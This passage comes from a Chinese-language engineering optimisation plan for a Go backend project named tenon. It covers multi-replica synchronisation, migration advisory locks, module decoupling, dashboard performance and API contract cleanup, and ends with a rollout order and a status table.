  2. **主动健康探测单活租约锁**：
     - 在 `registry.Service` 探测周期开始前，通过 `cache.Lock`（Redis 环境下为 `SET NX EX`）竞争租约锁 `gov:probe:leader`；仅持有锁的副本执行本轮主动探活，彻底消除多副本重复探测与 `failures` 状态分裂。

- **涉及文件**
  - `internal/platform/cache/`（新增轻量 `pubsub.go` 抽象）
  - `internal/govserver/server.go`（接入 `gov_revision` 跨副本广播）
  - `internal/modules/routemanage/policy.go`（接入 `route_policy` 信号）
  - `internal/modules/registry/service.go`（探活循环加租约锁）
  - `docs/governance.md`

- **验收标准**
  - 双副本 `tenon-gov` 共用同一 Redis 时，在副本 A 发布路由，挂在副本 B 的 SSE 客户端在 500ms 内收到 `revised` 事件并完成更新。
  - 双副本 `mono` 共用同一 Redis 时，在副本 A 收紧接口鉴权覆盖后，副本 B 在 500ms 内开始拦截匿名请求。
  - 双副本 `tenon-gov` 运行期间，目标业务实例每探测周期仅收到 **1 次**健康检查请求。

---

### OPT-08　多副本冷启动迁移（`migrate.Up`）与种子（`seed`）分布式互斥保护

- **现状与代码现场**
  - [internal/platform/config/config.go:1231-1232, 1307](../internal/platform/config/config.go#L1231-L1232) 默认 `migration.mode: versioned` 且 `db.seed: true`。
  - [internal/bootstrap/boot.go:246-278](../internal/bootstrap/boot.go#L246-L278) 与 [internal/platform/migrate/migrate.go:126-136](../internal/platform/migrate/migrate.go#L126-L136) 执行 `runner.Up(ctx)`、`missingModuleModels` 与 `seed()` 时**未加任何分布式锁**。
  - [deploy/k8s/tenon-core.yaml:61](../deploy/k8s/tenon-core.yaml#L61) 默认配置 `replicas: 2`，且未提供独立的迁移 Job / `initContainer`。

- **风险与触发链路**
  - K8s 首次按 `replicas: 2` 拉起或发版滚动升级遇到新迁移脚本时，两个 Pod 同时向 MySQL/PostgreSQL 执行同一版本 DDL（如 `CREATE TABLE` / `ALTER TABLE ADD COLUMN`）或同时写入初始管理员账号与内置菜单，后进入的 Pod 会因表已存在、索引重复或锁超时直接启动失败并进入 `CrashLoopBackOff`。

- **详细改造方案**
  1. **数据库原生 Advisory Lock 兜底**：
     - 在 `internal/platform/migrate/migrate.go`（白名单允许方言分支的文件，或通过 `database` 层提供 `WithMigrationLock(ctx, db, lockName, fn)` 辅助函数）：
       - MySQL 使用 `SELECT GET_LOCK('tenon_migrate', 30)` + `RELEASE_LOCK`；
       - PostgreSQL 使用 `SELECT pg_advisory_lock(<hash>)` + `pg_advisory_unlock`；
       - SQLite 依赖进程/文件锁无需额外分布式锁。
     - 将 `runner.Up`、`missingModuleModels` 与 `seed` 整体包裹在互斥窗口内，后到的实例等待锁释放后再次校验版本号与种子状态，直接幂等跳过。
  2. **生产 K8s 清单最佳实践**：
     - 在 `deploy/k8s/tenon-core.yaml` 中示范将迁移拆至 `initContainer`（执行 `./tenon migrate up`），业务容器配置 `TENON_MIGRATION_MODE: "off"`，避免业务进程权限过高（生产最小权限原则下业务账号甚至可收回 DDL 权限）。

- **涉及文件**
  - `internal/platform/migrate/migrate.go`（或新增 `internal/platform/database/lock.go`，需同步检查 `DIALECT_WHITELIST`）
  - `internal/bootstrap/boot.go`
  - `deploy/k8s/tenon-core.yaml`、`docs/deploy.md`

- **验收标准**
  - 针对全新空库（MySQL / PostgreSQL），同时启动 3 个 `tenon` 进程，所有进程均无 DDL/种子冲突错误并全部健康通过 `/readyz`。

---

### OPT-09　治理跨模块 `internal/model` 隐式直查，厘清 `service` 形态与分库微服务的演进边界

- **现状与代码现场**
  项目通过 `check_architecture.py` 完美实现了 Go 包级的模块零互导，但所有表结构集中定义在 [internal/model](../internal/model)，多个业务模块在未声明依赖的情况下**直接查询其他模块的专属表**：
  - [`dashboard`](../internal/modules/dashboard/dashboard.go#L62-L85) 未声明任何 `DependsOn`，却直接执行 `Model(&model.File{})`（属 `file` 模块）与 `Model(&model.OperationLog{})`（属 `audit` 模块），且**未检查 `.Count()` 返回的 `.Error`**。
  - [`flow`](../internal/modules/flow/engine.go#L189-L249) 仅声明依赖 `message`，却直接查询 `model.UserRole`、`model.User`、`model.Dept` 解析审批人。
  - [`apikey`](../internal/modules/apikey/service.go#L284) 声明无依赖，却直接查询 `model.Menu`。
  - 在 `micro.mode=service` 形态下，任意子服务仍强制加载 5 个 `AlwaysOn` 常驻模块（及 `menu`），且每次缓存未命中的请求都需通过 [`AuthGate`](../internal/middleware/gate.go#L183-L198) 直连中央库查询 `sys_session`、`sys_user` 与 `sys_role_menu`。

- **风险与触发链路**
  - **静默错误与表结构变更连带破坏**：若新产品包裁剪掉 `file` 或 `audit`（合法且依赖闭包通过），`dashboard` 每次加载都会在底层执行失败的 SQL（`no such table: sys_file`），前端静默展示为 `0` 且污染错误日志。
  - **微服务概念偏差**：如果团队误以为 `micro.mode=service` 支持「各领域服务独立数据库、独立发版表结构」，实际拆分时会立即卡在共享 `sys_session`/`sys_user`/`sys_menu` 与集中迁移账本上。

- **详细改造方案**
  1. **短期：消除隐式缺表查询并固化架构门禁**：
     - 将 `dashboard.Overview` 的非底座指标（文件数、操作日志数、趋势）改为 `modulekit` 可选统计契约（例如 `StatsContributor`），由 `file`、`audit` 等模块各自按需注册，彻底去掉 `dashboard` 对可选表的硬查询。
     - 在 [scripts/check_architecture.py](../scripts/check_architecture.py) 新增第 5 条规则 `rule_model_ownership`：从各模块 `module.go` 的 `Spec.Models` 自动提取「表归属矩阵」，禁止模块引用非自身且非 `baseModels` 白名单的 `model.*` 结构体（现存 `flow`/`apikey`/`user` 访问底座表的读行为先显式列入只读底座白名单，可选业务表必须零例外）。
  2. **长期（如需真正分库独立演进）：边界重构路线图**：
     - 明确在 [docs/microservices.md](microservices.md) 与 [docs/architecture.md](architecture.md) 标明：**当前 `service` 形态定位为「共享数据库的模块级计算扩缩容」，而非「Database-per-Service 独立数据自治微服务」**。
     - 若未来业务确实需要独立分库，演进步骤为：① 网关/统一认证服务前置完成 JWT 与 `sys_session` 校验；② 网关剥离公网伪造头后向内网签发**短期非对称签名（Ed25519/RS256）内部身份凭据**（内含 `uid`/`roles`/`perms` 摘要）；③ 业务子服务改为纯离线验签，不再挂载 `auth`/`menu` 也不再连中央用户库。

- **涉及文件**
  - `internal/modules/dashboard/dashboard.go`、`internal/platform/modulekit/contracts.go`
  - `internal/modules/file/module.go`、`internal/modules/audit/module.go`
  - `scripts/check_architecture.py`
  - `docs/microservices.md`

- **验收标准**
  - 在不含 `file` 和 `audit` 模块的定制发行版中调用 `GET /api/v1/dashboard/overview`，数据库日志中无任何 `no such table` 错误，返回指标结构清晰区分「不可用/未启用」与真实 `0`。
  - `scripts/check_architecture.py` 能拦截任意新增的跨可选模块 `model.*` 直接引用。

---

## 4. P2 级：高负载性能退化与工程闭环打磨

> 本组问题不会阻塞小规模上线，但影响十万级数据量性能、新开发者克隆体验、合规等级以及长期契约演进。

### OPT-10　工作台趋势全量日志拉回内存聚合与登录热路径多次写事务优化

- **现状与代码现场**
  - [internal/modules/dashboard/dashboard.go:57-91](../internal/modules/dashboard/dashboard.go#L57-L91) 每次请求无缓存串行执行 **12 条 SQL**。
  - [internal/modules/dashboard/dashboard.go:93-120](../internal/modules/dashboard/dashboard.go#L93-L120) 的 `trend()` 为规避 SQLite / MySQL / PostgreSQL 日期截断 SQL 差异，直接将近 7 天**全部 `sys_login_log` 与 `sys_operation_log` 的 `created_at` 行记录全量拉回 Go 内存**再循环计数。
  - [internal/modules/auth/login.go:99-110](../internal/modules/auth/login.go#L99-L110) 单次成功登录依次执行 3 次独立写库（创建 `sys_session`、更新 `sys_user` 登录统计、写 `sys_login_log`）。

- **风险与触发链路**
  - 当日操作审计量达到 10 万级（7 天 70 万行）时，每次打开后台首页都会触发数 MB~数十 MB 的瞬时内存分配与慢查询，多人同时刷新会拖慢整个实例的数据库连接池。
  - SQLite 串行写模型下，并发登录峰值会因多次独立事务写增加 `SQLITE_BUSY` 争用概率。

- **详细改造方案**
  1. **`Overview` 短时缓存 + 按天分桶查询**：
     - 复用 `cache.Remember` 为 `Overview` 增加 `15~30s` 缓存（键 `dashboard:overview`），杜绝高频刷新穿透数据库。
     - `trend()` 改为按天 `[dayStart, dayEnd)` 区间直接执行 `COUNT(*)`（共 14 次轻量索引覆盖计数，三方言零 SQL 差异且恒定 `O(1)` 内存），或后续引入按小时/按天轻量汇总表由定时任务滚动维护。
  2. **登录热路径精简**：将非强一致的 `last_login_at`/`login_count` 与 `sys_login_log` 合并进异步事件或单次事务提交（仅保留 `sys_session` 写入在关键同步路径）。

- **涉及文件**
  - `internal/modules/dashboard/dashboard.go`、`internal/modules/dashboard/dashboard_test.go`
  - `internal/modules/auth/login.go`

- **验收标准**
  - 连续请求 `Overview` 两次，第二次不产生 SQL 查询。
  - 在 10 万条模拟操作日志下调用 `trend()`，Go 堆分配保持 KB 级常数水平而非随日志行数线性增长。

---

### OPT-11　克隆即编译自包含性、文档非受控数字消除与强合规审计兜底

- **现状与代码现场**
  1. **新克隆仓库缺少 `web/dist/.gitkeep`**：[.gitignore:46-49](../.gitignore#L46-L49) 明确写了 `!web/dist/.gitkeep` 并在注释中指出「目录为空会导致 `go build` 失败」，但当前 Git 索引并未跟踪 `web/dist/.gitkeep`（`web/vite.config.ts:29` 开启了 `emptyOutDir: true`）。在全新克隆且未先执行前端构建的环境中，直接运行 `go test ./...` 或 `python3 scripts/check_docs.py` 会在 [web/embed.go:9](../web/embed.go#L9) 报错 `pattern all:dist: no matching files found`。
  2. **README 非受控段落数字漂移（已部分收敛）**：`check_docs.py` 校验的统计块当前为 **233 条 REST 接口**、**治理面 23 个模块**；正文散落数字（原 `231 条 REST`、`共 19 个模块、166 条路由`）已与统计块对齐，[docs/architecture.md](architecture.md) 审计队列容量已由 `2048` 更正为代码值 `1024`，`session.cleanup` 周期同步为每小时。仍待办：正文里易漂移的静态数字尽量改为引用事实基线或源码常量，避免随迭代再次失真。
  3. **审计日志满载丢弃策略单一**：[internal/modules/audit/service.go:40-47](../internal/modules/audit/service.go#L40-L47) 的 `Push` 使用容量 `1024` 的内存 channel，队列满时直接丢弃并打一条 `Warn`（且无独立丢弃计数 Prometheus 指标），进程意外 `kill -9` 亦会丢失队列中未刷盘条目。

- **详细改造方案**
  1. **恢复并守住 `web/dist/.gitkeep`**：将空占位文件 `web/dist/.gitkeep` 提交进 Git；在 [Makefile](../Makefile) 的 `web` 构建目标结尾追加 `touch $(WEB_DIR)/dist/.gitkeep`（避免 `vite build` 的 `emptyOutDir` 删除占位文件导致下次清理回归）。
  2. **消除正文重复硬编码数字**：将 README 第 33 行、第 252 行及 `docs/architecture.md` 中的静态数字修正为指向事实基线或与源码对齐（如将审计队列容量抽成常量或修正文档为 `1024`）。
  3. **审计队列可观测与强合规背压选项**：
     - 新增 `tenon_audit_dropped_total` 指标并在队列满时递增；
     - 增加配置项 `audit.drop_policy`：默认 `drop`（保持非阻塞高可用，适合通用后台）；强合规场景可选 `block`（带短超时阻塞背压）或本地 WAL 溢写文件兜底。

- **涉及文件**
  - `web/dist/.gitkeep`（后续专项提交恢复）、`Makefile`
  - `README.md`、`docs/architecture.md`
  - `internal/modules/audit/service.go`、`pkg/telemetry/telemetry.go`

- **验收标准**
  - 全新克隆仓库不跑 `pnpm build` 即可直接通过 `go vet ./...`、`go test ./internal/platform/...` 与 `python3 scripts/check_docs.py`。
  - 模拟审计队列满载时，Prometheus `/metrics` 中 `tenon_audit_dropped_total` 精确递增；切换 `block` 策略时零丢弃。

---

### OPT-12　渐进式具名响应 DTO 替代 `gin.H` 与前端聚合 API 例外收敛

- **现状与代码现场**
  1. 大量 Handler 直接返回 `response.OK(c, gin.H{...})`，导致自动脚本生成的 Swagger 注解（如 [internal/modules/dashboard/dashboard.go:134](../internal/modules/dashboard/dashboard.go#L134)）统一退化为 `@Success 200 {object} map[string]interface{}`，`/docs` 页面缺乏真实响应字段与类型契约，无法支撑客户端 SDK 自动生成。
  2. [internal/modules/system/module.go](../internal/modules/system/module.go) 一个 Go 包内注册了 `dict` / `config` / `notice` / `environment` 四个模块，对应前端 [web/scripts/check-module-deps.mjs:50-72](../web/scripts/check-module-deps.mjs#L50-L72) 必须硬编码维护 `API_FILE_EXCEPTIONS`（覆盖 `ops.ts`、`system.ts`、`cn.ts`），打破了其余模块「目录即模块、零登记扩展」的对称性。

- **详细改造方案**
  1. **增量具名 DTO 原则（不做高风险全量重写）**：遵循 [architecture.md §13.9](architecture.md#139-抽象的成本按回归面算不按干净程度算) 的教训，不一次性改写上百处老接口，而是约定「**新增接口与触碰修改的接口必须使用具名响应 Struct**」；同时升级 `scripts/gen_swagger_annotations.py`，支持读取路由处理器对应的响应 DTO 类型注解。
  2. **收敛前端 API 文件命名**：将 `web/src/api/ops.ts` 与 `system.ts` 按后端模块拆分为单模块文件（如 `job.ts`、`file.ts`、`audit.ts`、`dict.ts`、`notice.ts`、`environment.ts`），使 `AGGREGATE_FILES` 与 `API_FILE_EXCEPTIONS` 逐步清空，新增模块完全零手工登记。
  3. **明确单租户商业交付边界**：当前全局缓存键（`dict:data`、`config:public`、`authz:version`）、全量内存部门树递归及业务表唯一索引均建立在单租户假设上。建议保持「一客一实例 / 一库」私有化定位，**不强行**在内核层塞入 `tenant_id`（避免破坏简洁性与多出全链路漏隔离风险）。

- **涉及文件**
  - `scripts/gen_swagger_annotations.py`、各新增/修改模块 `handler.go`
  - `web/src/api/*.ts`、`web/scripts/check-module-deps.mjs`

- **验收标准**
  - 新增模块的 OpenAPI 文档中 `@Success 200` 正确展示具名响应字段结构而非 `map[string]interface{}`。
  - 前端 `API_FILE_EXCEPTIONS` 条目逐批递减直至清空，`make check-web-deps` 全绿。

---

## 5. 建议落地顺序

```text
第一期（安全与并发快修 · P0，建议单 PR 逐项合入）
  OPT-01 网关剥离 X-Internal-Token & 注册接口迁入 /internal/gov/instances/*
    └─▶ OPT-02 治理快照按分区裁剪 + 本地快照剔除密文/敏感项
  OPT-04 修复 localCache.Incr 旁路无界 Map/过期失真 + localLimiter 容量 LRU（独立无依赖）
  OPT-03 Config 改用 atomic.Pointer[Config] + 修复伪热更中间件（独立无依赖）

第二期（多副本与网关生产化 · P1）
  OPT-05 补齐 server.trusted_proxies 环境变量绑定 + 网关挂载边缘限流
  OPT-06 govserver.Build 按灰度命中桶共享缓存 + singleflight
  OPT-08 migrate / seed 增加 DB Advisory Lock + K8s initContainer 示范
  OPT-07 抽象轻量 Pub/Sub 统一收敛策略/治理/配置跨副本同步 + 探活选主
  OPT-09 dashboard 统计契约解耦 + check_architecture.py 第 5 条模型归属门禁

第三期（高负载性能与工程契约 · P2，按需排期）
  OPT-11 恢复 web/dist/.gitkeep 跟踪 + 清理文档漂移数字 + 审计丢弃指标与背压
  OPT-10 dashboard 缓存与分桶计数 + 登录热路径精简
  OPT-12 渐进式具名响应 DTO + 前端聚合 API 文件拆分
```

## 6. 状态追踪表

| 编号 | 优化项 | 优先级 | 归属域 | 状态 | 备注 |
| --- | --- | --- | --- | --- | --- |
| OPT-01 | 网关剥离 `X-Internal-Token` 与注册接口隔离 | P0 | 安全与信任边界 | ✅ 已完成 | 需同步更新 `pkg/gov` 与网关测试 |
| OPT-02 | 治理快照最小权限裁剪与禁止明文落盘 | P0 | 安全与信任边界 | ✅ 已完成 | 依赖 OPT-01 先完成信任域切分 |
| OPT-03 | `Config` 改为 `atomic.Pointer` 不可变快照 | P0 | 并发与内存模型 | ✅ 已完成 | 需补 `-race` 并发读写测试 |
| OPT-04 | 修复 `localCache.Incr` 与 `localLimiter` 上限 | P0 | 并发与内存模型 | ✅ 已完成 | 独立改动，修复即收益 |
| OPT-05 | 补齐 `trusted_proxies` 绑定与网关边缘限流 | P1 | 网络与边缘防护 | ✅ 已完成 | 同步修正 K8s 部署清单示例 |
| OPT-06 | `govserver.Build` 灰度桶缓存与单飞 | P1 | 分布式与性能 | ✅ 已完成 | 把控制面查库压力从 `O(N)` 降为 `O(1)` |
| OPT-07 | 收敛跨实例同步机制与控制面多副本高可用 | P1 | 分布式一致性 | ✅ 已完成 | 复用现有 Redis 连接，保留轮询兜底 |
| OPT-08 | 冷启动迁移与种子分布式互斥锁 | P1 | 分布式与部署 | ✅ 已完成 | 覆盖 MySQL / PG 真库并发启动验证 |
| OPT-09 | 跨模块 `model.*` 解耦与 `service` 边界明晰 | P1 | 模块化与数据自治 | ✅ 已完成 | 建议同步扩展 `check_architecture.py` |
| OPT-10 | 工作台缓存/分桶聚合与登录写路径优化 | P2 | 性能与存储 | ✅ 已完成 | 压测验证十万级日志场景 |
| OPT-11 | `web/dist/.gitkeep`、文档对齐与审计兜底 | P2 | 工程闭环与合规 | ✅ 已完成 | 补 `tenon_audit_dropped_total` |
| OPT-12 | 渐进式具名响应 DTO 与聚合 API 收敛 | P2 | 契约与可维护性 | ✅ 已完成 | 遵循「触碰即重构」不一次性重写 |
